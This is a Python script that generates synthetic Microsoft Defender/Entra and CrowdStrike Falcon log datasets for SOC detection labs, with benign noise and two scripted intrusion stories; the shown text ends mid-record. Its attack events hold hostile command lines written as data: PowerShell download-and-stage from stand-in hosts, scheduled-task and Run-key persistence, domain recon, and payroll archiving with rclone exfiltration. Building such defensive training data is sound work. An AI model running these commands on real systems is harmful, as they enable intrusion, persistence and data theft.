#!/usr/bin/env python3
"""Deterministically generate two large, realistic, sanitized SOC lab datasets:
  1) data/mde_logs.json    (~550 MDE + Entra ID + M365 raw events)
  2) data/falcon_logs.json (~550 CrowdStrike Falcon raw events)

Uses RFC 5737 documentation IPs and .example.invalid domains exclusively.
"""

from __future__ import annotations

import datetime as dt
import hashlib
import json
import random
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
DATA_DIR = ROOT / "data"
RNG = random.Random(20261227)


def iso_z(t: dt.datetime) -> str:
    return t.astimezone(dt.timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.") + f"{t.microsecond // 1000:03d}Z"


def fake_sha256(seed: str) -> str:
    return hashlib.sha256(f"lab-placeholder:{seed}".encode("utf-8")).hexdigest()


def rand_time(base: dt.datetime, span_minutes: int) -> dt.datetime:
    return base + dt.timedelta(seconds=RNG.randint(0, span_minutes * 60))


# ===========================================================================
# LAB 1: MDE / Sentinel (KQL) — "Operation Silent Click"
# Story:
#   - Target user: sara.hassan (Finance Analyst, WS-FIN-014, 10.10.20.44)
#   - Lure: Fake CAPTCHA/verify page -> Win+R -> explorer.exe spawns powershell.exe
#   - Network: PowerShell reaches 203.0.113.77 (verify-docs.example.invalid) & fetches helper
#   - File drop: C:\Users\sara.hassan\AppData\Local\Temp\inv_helper.ps1
#   - Persistence: Scheduled task \FinanceSyncUpdate + HKCU Run key
#   - Credential/Discovery: Recon burst (whoami, nltest, net)
#   - Cloud pivot: SigninLogs impossible travel (EG -> DE) + MFA fatigue -> success
#   - Cloud persistence: Suspicious OAuth app consent ("DocsSyncPro") + Exchange Inbox Rule
#   - Exfiltration: SharePoint bulk download (14 flagged docs in lab slice) + Archive upload
# ===========================================================================
def build_mde_dataset() -> tuple[list[dict], dict]:
    base = dt.datetime(2026, 12, 27, 8, 0, 0, tzinfo=dt.timezone.utc)
    events: list[dict] = []

    hosts = [
        ("WS-FIN-011", "10.10.20.41", "omar.adel"),
        ("WS-FIN-012", "10.10.20.42", "mona.kamal"),
        ("WS-FIN-014", "10.10.20.44", "sara.hassan"),
        ("WS-HR-003", "10.10.30.15", "nada.tarek"),
        ("WS-IT-007", "10.10.10.22", "kareem.nabil"),
        ("WS-DEV-002", "10.10.40.18", "youssef.ali"),
        ("WS-SAL-009", "10.10.50.31", "hassan.ramy"),
        ("WS-ENG-005", "10.10.40.29", "dina.mahmoud"),
        ("SRV-FILE-01", "10.10.100.12", "svc_backup"),
        ("SRV-SQL-01", "10.10.100.25", "svc_sql"),
    ]

    benign_procs = [
        ("explorer.exe", "chrome.exe", r"C:\Program Files\Google\Chrome\Application", '"chrome.exe" --profile-directory=Default'),
        ("explorer.exe", "msedge.exe", r"C:\Program Files (x86)\Microsoft\Edge\Application", '"msedge.exe" --no-startup-window'),
        ("explorer.exe", "outlook.exe", r"C:\Program Files\Microsoft Office\root\Office16", '"outlook.exe"'),
        ("explorer.exe", "teams.exe", r"C:\Users\User\AppData\Local\Microsoft\Teams", '"teams.exe" --process-start-args'),
        ("explorer.exe", "winword.exe", r"C:\Program Files\Microsoft Office\root\Office16", '"winword.exe" /n "Q4_Report.docx"'),
        ("explorer.exe", "excel.exe", r"C:\Program Files\Microsoft Office\root\Office16", '"excel.exe" "Budget_2026.xlsx"'),
        ("services.exe", "svchost.exe", r"C:\Windows\System32", "svchost.exe -k netsvcs -p"),
        ("svchost.exe", "RuntimeBroker.exe", r"C:\Windows\System32", "RuntimeBroker.exe -Embedding"),
        ("svchost.exe", "TiWorker.exe", r"C:\Windows\WinSxS", "TiWorker.exe -Embedding"),
        ("services.exe", "MsMpEng.exe", r"C:\ProgramData\Microsoft\Windows Defender", "MsMpEng.exe"),
        ("chrome.exe", "chrome.exe", r"C:\Program Files\Google\Chrome\Application", "chrome.exe --type=renderer"),
        ("msedge.exe", "msedge.exe", r"C:\Program Files (x86)\Microsoft\Edge\Application", "msedge.exe --type=utility"),
        ("cmd.exe", "ipconfig.exe", r"C:\Windows\System32", "ipconfig /all"),
        ("svchost.exe", "backgroundTaskHost.exe", r"C:\Windows\System32", "backgroundTaskHost.exe"),
        ("explorer.exe", "notepad.exe", r"C:\Windows\System32", "notepad.exe notes.txt"),
    ]

    benign_urls = [
        ("198.51.100.10", 443, "login.microsoftonline.com"),
        ("198.51.100.11", 443, "outlook.office365.com"),
        ("198.51.100.12", 443, "teams.microsoft.com"),
        ("198.51.100.13", 443, "corp-portal.example.invalid"),
        ("198.51.100.14", 443, "windowsupdate.example.invalid"),
        ("198.51.100.15", 443, "cdn-static.example.invalid"),
        ("198.51.100.16", 443, "sharepoint.example.invalid"),
        ("10.10.100.12", 445, "SRV-FILE-01.corp.example.invalid"),
    ]

    # --- Heavy realistic enterprise background noise (~2,100+ events) ---
    extra_hosts = [
        ("WS-LEG-001", "10.10.60.11", "layla.samir"),
        ("WS-LEG-002", "10.10.60.12", "rami.youssef"),
        ("WS-EXC-001", "10.10.70.10", "tarek.mansour"),
        ("WS-SAL-012", "10.10.50.42", "heba.ali"),
        ("WS-ENG-009", "10.10.40.39", "ziad.hany"),
        ("WS-IT-009", "10.10.10.29", "salma.nasr"),
        ("SRV-DC-01", "10.10.1.10", "SYSTEM"),
        ("SRV-BKUP-01", "10.10.100.30", "svc_backup"),
    ]
    hosts.extend(extra_hosts)

    for i in range(720):
        host, _ip, user = RNG.choice(hosts)
        parent, child, folder, cmd = RNG.choice(benign_procs)
        if host in ("WS-IT-007", "WS-IT-009") and i % 18 == 0:
            parent, child, folder, cmd = ("explorer.exe", "powershell.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0", "powershell.exe -NoProfile -File C:\\IT\\healthcheck.ps1")
        events.append({
            "Table": "DeviceProcessEvents",
            "Timestamp": iso_z(rand_time(base, 480)),
            "DeviceName": host,
            "AccountName": user,
            "ActionType": "ProcessCreated",
            "InitiatingProcessFileName": parent,
            "FileName": child,
            "FolderPath": folder,
            "ProcessCommandLine": cmd,
            "ProcessId": RNG.randint(1200, 9800),
            "ProcessIntegrityLevel": "High" if user.startswith("svc_") else "Medium",
            "SHA256": fake_sha256(f"benign-proc-{child}-{i%20}"),
        })

    for i in range(520):
        host, _ip, user = RNG.choice(hosts)
        rip, rport, rurl = RNG.choice(benign_urls)
        proc = RNG.choice(["chrome.exe", "msedge.exe", "teams.exe", "outlook.exe", "svchost.exe"])
        events.append({
            "Table": "DeviceNetworkEvents",
            "Timestamp": iso_z(rand_time(base, 480)),
            "DeviceName": host,
            "AccountName": user,
            "ActionType": "ConnectionSuccess",
            "InitiatingProcessFileName": proc,
            "RemoteIP": rip,
            "RemoteIPType": "Private" if rip.startswith("10.") else "Public",
            "RemotePort": rport,
            "RemoteUrl": rurl,
        })

    for i in range(280):
        host, _ip, user = RNG.choice(hosts)
        fname = RNG.choice(["Q4_Summary.xlsx", "Meeting_Notes.docx", "ChromeUpdate.tmp", "cache_01.dat", "invoice_approved.pdf", "logo.png", "backup_index.dat", "slides_final.pptx"])
        events.append({
            "Table": "DeviceFileEvents",
            "Timestamp": iso_z(rand_time(base, 480)),
            "DeviceName": host,
            "RequestAccountName": user,
            "ActionType": "FileCreated",
            "InitiatingProcessFileName": RNG.choice(["chrome.exe", "winword.exe", "excel.exe", "outlook.exe"]),
            "FileName": fname,
            "FolderPath": rf"C:\Users\{user}\Documents",
            "SHA256": fake_sha256(f"benign-file-{fname}-{i}"),
        })

    for i in range(130):
        host, _ip, user = RNG.choice(hosts)
        events.append({
            "Table": "DeviceRegistryEvents",
            "Timestamp": iso_z(rand_time(base, 480)),
            "DeviceName": host,
            "AccountName": user,
            "ActionType": "RegistryValueSet",
            "RegistryKey": r"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run",
            "RegistryValueName": RNG.choice(["OneDrive", "Teams", "EdgeUpdate"]),
            "RegistryValueData": RNG.choice([r"C:\Program Files\OneDrive\OneDrive.exe", r"C:\Users\User\AppData\Local\Microsoft\Teams\Update.exe"]),
            "InitiatingProcessFileName": RNG.choice(["OneDriveSetup.exe", "Update.exe"]),
        })

    for i in range(120):
        host, _ip, user = RNG.choice(hosts)
        events.append({
            "Table": "DeviceEvents",
            "Timestamp": iso_z(rand_time(base, 480)),
            "DeviceName": host,
            "AccountName": user,
            "ActionType": RNG.choice(["AntivirusScanCompleted", "BrowserLaunchedToOpenUrl", "ScheduledTaskUpdated", "FirewallRuleUpdated"]),
            "InitiatingProcessFileName": RNG.choice(["MsMpEng.exe", "chrome.exe", "svchost.exe"]),
            "FileName": RNG.choice(["", "taskhostw.exe", "msedge.exe"]),
            "AdditionalFields": "Routine endpoint telemetry",
        })

    for i in range(220):
        host, ip, user = RNG.choice(hosts[:14])
        events.append({
            "Table": "SigninLogs",
            "Timestamp": iso_z(rand_time(base, 480)),
            "UserPrincipalName": f"{user}@corp.example.invalid",
            "IPAddress": ip,
            "Country": "EG",
            "ResultType": "0" if i % 11 != 0 else "50126",
            "AppDisplayName": RNG.choice(["Microsoft 365", "Microsoft Teams", "Outlook Web"]),
            "ClientAppUsed": "Browser",
            "UserAgent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edg/132.0",
        })

    # Legitimate traveler decoy: omar.adel signs in from UAE (AE) on managed Windows Edge!
    events.append({
        "Table": "SigninLogs",
        "Timestamp": "2026-12-27T09:15:22.000Z",
        "UserPrincipalName": "omar.adel@corp.example.invalid",
        "IPAddress": "198.51.100.77",
        "Country": "AE",
        "ResultType": "0",
        "AppDisplayName": "Microsoft 365",
        "ClientAppUsed": "Browser",
        "UserAgent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edg/132.0",
    })

    for i in range(130):
        host, ip, user = RNG.choice(hosts[:14])
        events.append({
            "Table": "CloudAppEvents",
            "Timestamp": iso_z(rand_time(base, 480)),
            "AccountId": f"{user}@corp.example.invalid",
            "Application": RNG.choice(["Microsoft SharePoint Online", "Microsoft Exchange Online", "Microsoft OneDrive for Business"]),
            "ActionType": RNG.choice(["FileDownloaded", "FilePreviewed", "MailItemsAccessed"]),
            "IPAddress": ip,
            "CountryCode": "EG",
            "Target": RNG.choice(["Q4_Deck.pptx", "Policy_2026.pdf", "SharedInbox", "OrgChart.pdf"]),
        })

    for i in range(45):
        events.append({
            "Table": "AuditLogs",
            "Timestamp": iso_z(rand_time(base, 480)),
            "OperationName": RNG.choice(["Update user", "Reset password (by admin)", "User registered security info"]),
            "Result": "success",
            "Actor": "it.admin@corp.example.invalid",
            "ActorIP": "10.10.10.22",
            "TargetResource": RNG.choice(["omar.adel", "mona.kamal", "dina.mahmoud", "layla.samir", "ziad.hany"]),
            "Details": "Routine IT directory administration",
        })

    # --- COMPLETE ATTACK STORY: "Operation Silent Click" ---
    evil_ip = "203.0.113.77"
    evil_domain = "verify-docs.example.invalid"
    exfil_ip = "203.0.113.91"
    exfil_domain = "drop-box.example.invalid"
    drop_hash = fake_sha256("inv_helper.ps1")

    attack_events = [
        # 1. ClickFix execution (09:42:18Z)
        {
            "Table": "DeviceProcessEvents",
            "Timestamp": "2026-12-27T09:42:18.410Z",
            "DeviceName": "WS-FIN-014",
            "AccountName": "sara.hassan",
            "ActionType": "ProcessCreated",
            "InitiatingProcessFileName": "explorer.exe",
            "FileName": "powershell.exe",
            "FolderPath": r"C:\Windows\System32\WindowsPowerShell\v1.0",
            "ProcessCommandLine": r'powershell.exe -w hidden -NoProfile -Command "irm https://verify-docs.example.invalid/stage/check.ps1 | Out-File $env:TEMP\inv_helper.ps1"',
            "ProcessId": 7742,
            "ProcessIntegrityLevel": "Medium",
            "SHA256": fake_sha256("powershell.exe"),
        },
        # 2. Outbound fetch to C2 stage (09:42:22Z)
        {
            "Table": "DeviceNetworkEvents",
            "Timestamp": "2026-12-27T09:42:22.120Z",
            "DeviceName": "WS-FIN-014",
            "AccountName": "sara.hassan",
            "ActionType": "ConnectionSuccess",
            "InitiatingProcessFileName": "powershell.exe",
            "RemoteIP": evil_ip,
            "RemoteIPType": "Public",
            "RemotePort": 443,
            "RemoteUrl": f"https://{evil_domain}/stage/check.ps1",
        },
        # 3. Staged script written to Temp (09:42:25Z)
        {
            "Table": "DeviceFileEvents",
            "Timestamp": "2026-12-27T09:42:25.880Z",
            "DeviceName": "WS-FIN-014",
            "RequestAccountName": "sara.hassan",
            "ActionType": "FileCreated",
            "InitiatingProcessFileName": "powershell.exe",
            "FileName": "inv_helper.ps1",
            "FolderPath": r"C:\Users\sara.hassan\AppData\Local\Temp",
            "SHA256": drop_hash,
        },
        # 4. Persistence: Scheduled Task (09:43:10Z)
        {
            "Table": "DeviceProcessEvents",
            "Timestamp": "2026-12-27T09:43:10.050Z",
            "DeviceName": "WS-FIN-014",
            "AccountName": "sara.hassan",
            "ActionType": "ProcessCreated",
            "InitiatingProcessFileName": "powershell.exe",
            "FileName": "schtasks.exe",
            "FolderPath": r"C:\Windows\System32",
            "ProcessCommandLine": r'schtasks.exe /create /tn "\FinanceSyncUpdate" /tr "powershell.exe -w hidden -File C:\Users\sara.hassan\AppData\Local\Temp\inv_helper.ps1" /sc minute /mo 30',
            "ProcessId": 7810,
            "ProcessIntegrityLevel": "Medium",
            "SHA256": fake_sha256("schtasks.exe"),
        },
        # 5. Persistence: HKCU Run Key (09:43:18Z)
        {
            "Table": "DeviceRegistryEvents",
            "Timestamp": "2026-12-27T09:43:18.310Z",
            "DeviceName": "WS-FIN-014",
            "AccountName": "sara.hassan",
            "ActionType": "RegistryValueSet",
            "RegistryKey": r"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run",
            "RegistryValueName": "FinanceSyncHelper",
            "RegistryValueData": r"powershell.exe -w hidden -File C:\Users\sara.hassan\AppData\Local\Temp\inv_helper.ps1",
            "InitiatingProcessFileName": "powershell.exe",
        },
        # 6. AD Discovery Burst (09:44:02Z - 09:44:28Z)
        {
            "Table": "DeviceProcessEvents",
            "Timestamp": "2026-12-27T09:44:02.000Z",
            "DeviceName": "WS-FIN-014",
            "AccountName": "sara.hassan",
            "ActionType": "ProcessCreated",
            "InitiatingProcessFileName": "powershell.exe",
            "FileName": "whoami.exe",
            "FolderPath": r"C:\Windows\System32",
            "ProcessCommandLine": "whoami.exe /all",
            "ProcessId": 7901,
            "ProcessIntegrityLevel": "Medium",
            "SHA256": fake_sha256("whoami.exe"),
        },
        {
            "Table": "DeviceProcessEvents",
            "Timestamp": "2026-12-27T09:44:09.000Z",
            "DeviceName": "WS-FIN-014",
            "AccountName": "sara.hassan",
            "ActionType": "ProcessCreated",
            "InitiatingProcessFileName": "powershell.exe",
            "FileName": "nltest.exe",
            "FolderPath": r"C:\Windows\System32",
            "ProcessCommandLine": "nltest.exe /domain_trusts",
            "ProcessId": 7914,
            "ProcessIntegrityLevel": "Medium",
            "SHA256": fake_sha256("nltest.exe"),
        },
        {
            "Table": "DeviceProcessEvents",
            "Timestamp": "2026-12-27T09:44:16.000Z",
            "DeviceName": "WS-FIN-014",
            "AccountName": "sara.hassan",
            "ActionType": "ProcessCreated",
            "InitiatingProcessFileName": "powershell.exe",
            "FileName": "net.exe",
            "FolderPath": r"C:\Windows\System32",
            "ProcessCommandLine": 'net.exe group "Domain Admins" /domain',
            "ProcessId": 7922,
            "ProcessIntegrityLevel": "Medium",
            "SHA256": fake_sha256("net.exe"),
        },
        {
            "Table": "DeviceProcessEvents",
            "Timestamp": "2026-12-27T09:44:25.000Z",
            "DeviceName": "WS-FIN-014",
            "AccountName": "sara.hassan",
            "ActionType": "ProcessCreated",
            "InitiatingProcessFileName": "powershell.exe",
            "FileName": "dsquery.exe",
            "FolderPath": r"C:\Windows\System32",
            "ProcessCommandLine": "dsquery.exe user -limit 50",
            "ProcessId": 7938,
            "ProcessIntegrityLevel": "Medium",
            "SHA256": fake_sha256("dsquery.exe"),
        },
        # 7. Archive staging + transfer utility (09:48:00Z - 09:49:10Z)
        {
            "Table": "DeviceProcessEvents",
            "Timestamp": "2026-12-27T09:48:00.000Z",
            "DeviceName": "WS-FIN-014",
            "AccountName": "sara.hassan",
            "ActionType": "ProcessCreated",
            "InitiatingProcessFileName": "powershell.exe",
            "FileName": "7z.exe",
            "FolderPath": r"C:\Program Files\7-Zip",
            "ProcessCommandLine": r'7z.exe a C:\Users\Public\fin_q4_bundle.7z C:\Users\sara.hassan\Documents\Payroll\*',
            "ProcessId": 8104,
            "ProcessIntegrityLevel": "Medium",
            "SHA256": fake_sha256("7z.exe"),
        },
        {
            "Table": "DeviceProcessEvents",
            "Timestamp": "2026-12-27T09:49:10.000Z",
            "DeviceName": "WS-FIN-014",
            "AccountName": "sara.hassan",
            "ActionType": "ProcessCreated",
            "InitiatingProcessFileName": "powershell.exe",
            "FileName": "rclone.exe",
            "FolderPath": r"C:\Users\sara.hassan\AppData\Local\Temp",
            "ProcessCommandLine": r"rclone.exe copy C:\Users\Public\fin_q4_bundle.7z remote:drop-bucket/fin",
            "ProcessId": 8190,
            "ProcessIntegrityLevel": "Medium",
            "SHA256": fake_sha256("rclone.exe"),
        },
        {
            "Table": "DeviceNetworkEvents",
            "Timestamp": "2026-12-27T09:49:14.000Z",
            "DeviceName": "WS-FIN-014",
            "AccountName": "sara.hassan",
            "ActionType": "ConnectionSuccess",
            "InitiatingProcessFileName": "rclone.exe",
            "RemoteIP": exfil_ip,
            "RemoteIPType": "Public",
            "RemotePort": 443,
            "RemoteUrl": f"https://{exfil_domain}/upload",
        },
    ]

    # 8. Cloud pivot: MFA Fatigue from Germany (DE) + Success (09:51Z - 09:53Z)
    for k in range(6):
        attack_events.append({
            "Table": "SigninLogs",
            "Timestamp": iso_z(dt.datetime(2026, 12, 27, 9, 51, k * 10, tzinfo=dt.timezone.utc)),
            "UserPrincipalName": "sara.hassan@corp.example.invalid",
            "IPAddress": "203.0.113.150",
            "Country": "DE",
            "ResultType": "500121",
            "AppDisplayName": "Microsoft 365",
            "ClientAppUsed": "Browser",
            "UserAgent": "Mozilla/5.0 (X11; Linux x86_64) Firefox/131.0",
        })
    attack_events.append({
        "Table": "SigninLogs",
        "Timestamp": "2026-12-27T09:52:45.000Z",
        "UserPrincipalName": "sara.hassan@corp.example.invalid",
        "IPAddress": "203.0.113.150",
        "Country": "DE",
        "ResultType": "0",
        "AppDisplayName": "Microsoft 365",
        "ClientAppUsed": "Browser",
        "UserAgent": "Mozilla/5.0 (X11; Linux x86_64) Firefox/131.0",
    })

    # 9. Cloud persistence: OAuth App Consent + Inbox Forwarding Rule
    attack_events.append({
        "Table": "AuditLogs",
        "Timestamp": "2026-12-27T09:54:12.000Z",
        "OperationName": "Consent to application",
        "Result": "success",
        "Actor": "sara.hassan@corp.example.invalid",
        "ActorIP": "203.0.113.150",
        "TargetResource": "DocsSyncPro-External",
        "Details": "Delegated scopes: Mail.Read, Files.ReadWrite.All, offline_access",
    })
    attack_events.append({
        "Table": "CloudAppEvents",
        "Timestamp": "2026-12-27T09:55:04.000Z",
        "AccountId": "sara.hassan@corp.example.invalid",
        "Application": "Microsoft Exchange Online",
        "ActionType": "New-InboxRule",
        "IPAddress": "203.0.113.150",
        "CountryCode": "DE",
        "Target": "Rule: ArchiveInvoices | ForwardTo: billing-audit@ext-mail.example.invalid | MoveToFolder: RSS Subscriptions",
    })

    # 10. SharePoint bulk download (14 docs in lab slice)
    for k in range(14):
        attack_events.append({
            "Table": "CloudAppEvents",
            "Timestamp": iso_z(dt.datetime(2026, 12, 27, 9, 56, k * 3, tzinfo=dt.timezone.utc)),
            "AccountId": "sara.hassan@corp.example.invalid",
            "Application": "Microsoft SharePoint Online",
            "ActionType": "FileDownloaded",
            "IPAddress": "203.0.113.150",
            "CountryCode": "DE",
            "Target": f"Payroll_Confidential_{k+1:02d}.xlsx",
        })

    # Secondary decoy event on WS-IT-007 (legitimate admin scheduled task)
    attack_events.append({
        "Table": "DeviceProcessEvents",
        "Timestamp": "2026-12-27T10:12:00.000Z",
        "DeviceName": "WS-IT-007",
        "AccountName": "kareem.nabil",
        "ActionType": "ProcessCreated",
        "InitiatingProcessFileName": "explorer.exe",
        "FileName": "powershell.exe",
        "FolderPath": r"C:\Windows\System32\WindowsPowerShell\v1.0",
        "ProcessCommandLine": r"powershell.exe -NoProfile -File C:\IT\PatchCheck.ps1",
        "ProcessId": 6200,
        "ProcessIntegrityLevel": "High",
        "SHA256": fake_sha256("powershell.exe"),
    })

    events.extend(attack_events)
    events.sort(key=lambda e: e["Timestamp"])
    meta = {"drop_hash": drop_hash, "evil_ip": evil_ip, "exfil_ip": exfil_ip}
    return events, meta


# ===========================================================================
# LAB 2: CrowdStrike Falcon (Event Search / .fql) — "Operation Iron Vault"
# Story:
#   - External attacker (198.51.100.200) hits IIS web server SRV-WEB-02 (10.20.10.22)
#   - w3wp.exe spawns cmd.exe -> whoami / powershell download
#   - Drops C:\Windows\Temp\svc_check.exe -> writes scheduled task \CoreUpdater
#   - AD recon burst + LSASS handle open targeting lsass.exe
#   - Lateral movement via sc.exe remote service to SRV-APP-04 (10.20.10.44)
#   - C2 Beaconing (22 regular NetworkConnectIP4 hits to 203.0.113.55:8443)
#   - Defense evasion: wevtutil cl Security
#   - Also includes a decoy IP (192.0.2.88) failing logins (spray) against 10 users + 1 success!
# ===========================================================================
def build_falcon_dataset() -> tuple[list[dict], dict]:
    base = dt.datetime(2026, 12, 27, 10, 0, 0, tzinfo=dt.timezone.utc)
    events: list[dict] = []

    hosts = [
        ("WS-OPS-01", "10.20.50.11", "ali.mahmoud"),
        ("WS-OPS-02", "10.20.50.12", "reem.khaled"),
        ("WS-FIN-09", "10.20.60.19", "salma.farouk"),
        ("WS-IT-03", "10.20.40.13", "tariq.emad"),
        ("SRV-WEB-02", "10.20.10.22", "IIS APPPOOL\\Portal"),
        ("SRV-APP-04", "10.20.10.44", "svc_app"),
        ("SRV-DC-01", "10.20.1.10", "SYSTEM"),
        ("SRV-SQL-02", "10.20.10.60", "svc_sql"),
    ]

    benign_f_procs = [
        ("explorer.exe", r"\Device\HarddiskVolume3\Program Files\Google\Chrome\Application\chrome.exe", "chrome.exe --profile-directory=Default"),
        ("explorer.exe", r"\Device\HarddiskVolume3\Program Files (x86)\Microsoft\Edge\Application\msedge.exe", "msedge.exe"),
        ("services.exe", r"\Device\HarddiskVolume3\Windows\System32\svchost.exe", "svchost.exe -k LocalService"),
        ("services.exe", r"\Device\HarddiskVolume3\Windows\System32\MsMpEng.exe", "MsMpEng.exe"),
        ("explorer.exe", r"\Device\HarddiskVolume3\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE", "OUTLOOK.EXE"),
        ("explorer.exe", r"\Device\HarddiskVolume3\Program Files\Microsoft Office\root\Office16\EXCEL.EXE", "EXCEL.EXE Report.xlsx"),
        ("svchost.exe", r"\Device\HarddiskVolume3\Windows\System32\RuntimeBroker.exe", "RuntimeBroker.exe -Embedding"),
        ("explorer.exe", r"\Device\HarddiskVolume3\Windows\System32\notepad.exe", "notepad.exe todo.txt"),
    ]

    # Heavy background noise (~2,100+ Falcon events)
    extra_f_hosts = [
        ("WS-HR-04", "10.20.70.14", "mona.salem"),
        ("WS-DEV-06", "10.20.80.16", "karim.hassan"),
        ("WS-DEV-07", "10.20.80.17", "nour.ibrahim"),
        ("WS-SAL-05", "10.20.90.15", "hana.tarek"),
        ("WS-SEC-01", "10.20.40.25", "soc.scanner"),
        ("JMP-IT-01", "10.20.1.50", "it.jumpadmin"),
        ("SRV-BKUP-01", "10.20.10.90", "svc_backup"),
        ("SRV-FILE-02", "10.20.10.33", "svc_files"),
    ]
    hosts.extend(extra_f_hosts)

    for i in range(780):
        host, _ip, user = RNG.choice(hosts)
        parent, img, cmd = RNG.choice(benign_f_procs)
        events.append({
            "_time": iso_z(rand_time(base, 480)),
            "event_simpleName": "ProcessRollup2",
            "ComputerName": host,
            "UserName": user,
            "ParentBaseFileName": parent,
            "ImageFileName": img,
            "CommandLine": cmd,
            "SHA256HashData": fake_sha256(f"f-benign-{i%25}"),
        })

    for i in range(520):
        host, _ip, user = RNG.choice(hosts)
        dest_ip, dest_port, domain = RNG.choice([
            ("198.51.100.30", 443, "updates.example.invalid"),
            ("198.51.100.31", 443, "portal.example.invalid"),
            ("198.51.100.32", 443, "api-saas.example.invalid"),
            ("10.20.1.10", 389, "SRV-DC-01.corp.example.invalid"),
            ("10.20.10.60", 1433, "SRV-SQL-02.corp.example.invalid"),
            ("10.20.10.33", 445, "SRV-FILE-02.corp.example.invalid"),
        ])
        events.append({
            "_time": iso_z(rand_time(base, 480)),
            "event_simpleName": "NetworkConnectIP4",
            "ComputerName": host,
            "UserName": user,
            "ContextBaseFileName": RNG.choice(["chrome.exe", "msedge.exe", "svchost.exe", "OUTLOOK.EXE"]),
            "RemoteAddressIP4": dest_ip,
            "RemotePort": dest_port,
            "DomainName": domain,
        })

    for i in range(280):
        host, _ip, user = RNG.choice(hosts)
        events.append({
            "_time": iso_z(rand_time(base, 480)),
            "event_simpleName": "DnsRequest",
            "ComputerName": host,
            "UserName": user,
            "ContextBaseFileName": RNG.choice(["chrome.exe", "svchost.exe", "msedge.exe"]),
            "DomainName": RNG.choice(["portal.example.invalid", "updates.example.invalid", "mail.example.invalid", "time.example.invalid", "cdn.example.invalid"]),
        })

    for i in range(180):
        host, _ip, user = RNG.choice(hosts)
        events.append({
            "_time": iso_z(rand_time(base, 480)),
            "event_simpleName": "FileWritten",
            "ComputerName": host,
            "UserName": user,
            "ContextBaseFileName": RNG.choice(["EXCEL.EXE", "chrome.exe", "svchost.exe"]),
            "TargetFileName": rf"\Device\HarddiskVolume3\Users\{user}\Documents\doc_{i}.docx",
            "SHA256HashData": fake_sha256(f"f-doc-{i}"),
        })

    for i in range(180):
        host, ip, user = RNG.choice(hosts[:12])
        events.append({
            "_time": iso_z(rand_time(base, 480)),
            "event_simpleName": "UserLogon",
            "ComputerName": host,
            "UserName": user,
            "RemoteAddressIP4": ip,
            "Result": "success",
        })

    for i in range(45):
        host, ip, user = RNG.choice(hosts[:12])
        events.append({
            "_time": iso_z(rand_time(base, 480)),
            "event_simpleName": "UserLogonFailed",
            "ComputerName": host,
            "UserName": user,
            "RemoteAddressIP4": ip,
            "Result": "failure",
        })

    for i in range(45):
        host, _ip, user = RNG.choice(hosts)
        events.append({
            "_time": iso_z(rand_time(base, 480)),
            "event_simpleName": "RegGenericValueUpdate",
            "ComputerName": host,
            "UserName": user,
            "RegObjectName": r"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
            "RegValueName": RNG.choice(["OneDrive", "TeamsMachineInstaller", "EdgeAutoLaunch"]),
            "RegStringValue": r"C:\Program Files\OneDrive\OneDrive.exe",
            "ImageFileName": r"\Device\HarddiskVolume3\Program Files\OneDrive\OneDriveSetup.exe",
        })

    # Legitimate EDR LSASS noise (should be excluded!)
    for i in range(32):
        host, _ip, _user = RNG.choice(hosts)
        events.append({
            "_time": iso_z(rand_time(base, 480)),
            "event_simpleName": "LsassHandleOpen",
            "ComputerName": host,
            "UserName": "SYSTEM",
            "SourceProcessName": RNG.choice(["CSFalconService.exe", "MsMpEng.exe", "svchost.exe"]),
            "ImageFileName": r"\Device\HarddiskVolume3\Windows\System32\lsass.exe",
            "CommandLine": "",
        })

    # --- COMPLETE ATTACK STORY: "Operation Iron Vault" ---
    beacon_ip = "203.0.113.55"
    spray_ip = "192.0.2.88"
    drop_sha = fake_sha256("svc_check.exe")

    attack = [
        # 1. Webshell / initial execution on SRV-WEB-02 (11:12:04Z)
        {
            "_time": "2026-12-27T11:12:04.000Z",
            "event_simpleName": "ProcessRollup2",
            "ComputerName": "SRV-WEB-02",
            "UserName": "IIS APPPOOL\\Portal",
            "ParentBaseFileName": "w3wp.exe",
            "ImageFileName": r"\Device\HarddiskVolume3\Windows\System32\cmd.exe",
            "CommandLine": "cmd.exe /c whoami && powershell.exe -w hidden -Command \"Invoke-WebRequest https://vault-cdn.example.invalid/svc_check.exe -OutFile C:\\Windows\\Temp\\svc_check.exe\"",
            "SHA256HashData": fake_sha256("cmd.exe"),
        },
        # 2. DNS lookup for attacker staging domain
        {
            "_time": "2026-12-27T11:12:08.000Z",
            "event_simpleName": "DnsRequest",
            "ComputerName": "SRV-WEB-02",
            "UserName": "IIS APPPOOL\\Portal",
            "ContextBaseFileName": "powershell.exe",
            "DomainName": "vault-cdn.example.invalid",
        },
        # 3. Payload written to Windows\Temp
        {
            "_time": "2026-12-27T11:12:14.000Z",
            "event_simpleName": "FileWritten",
            "ComputerName": "SRV-WEB-02",
            "UserName": "IIS APPPOOL\\Portal",
            "ContextBaseFileName": "powershell.exe",
            "TargetFileName": r"\Device\HarddiskVolume3\Windows\Temp\svc_check.exe",
            "SHA256HashData": drop_sha,
        },
        # 4. Persistence: Scheduled Task
        {
            "_time": "2026-12-27T11:13:02.000Z",
            "event_simpleName": "ScheduledTaskRegistered",
            "ComputerName": "SRV-WEB-02",
            "UserName": "IIS APPPOOL\\Portal",
            "ParentBaseFileName": "cmd.exe",
            "TaskName": r"\CoreUpdater",
            "TaskExecCommand": r"C:\Windows\Temp\svc_check.exe --daemon",
        },
        # 5. AD Discovery Burst (11:14Z)
        {
            "_time": "2026-12-27T11:14:05.000Z",
            "event_simpleName": "ProcessRollup2",
            "ComputerName": "SRV-WEB-02",
            "UserName": "IIS APPPOOL\\Portal",
            "ParentBaseFileName": "svc_check.exe",
            "ImageFileName": r"\Device\HarddiskVolume3\Windows\System32\whoami.exe",
            "CommandLine": "whoami.exe /all",
            "SHA256HashData": fake_sha256("whoami.exe"),
        },
        {
            "_time": "2026-12-27T11:14:15.000Z",
            "event_simpleName": "ProcessRollup2",
            "ComputerName": "SRV-WEB-02",
            "UserName": "IIS APPPOOL\\Portal",
            "ParentBaseFileName": "svc_check.exe",
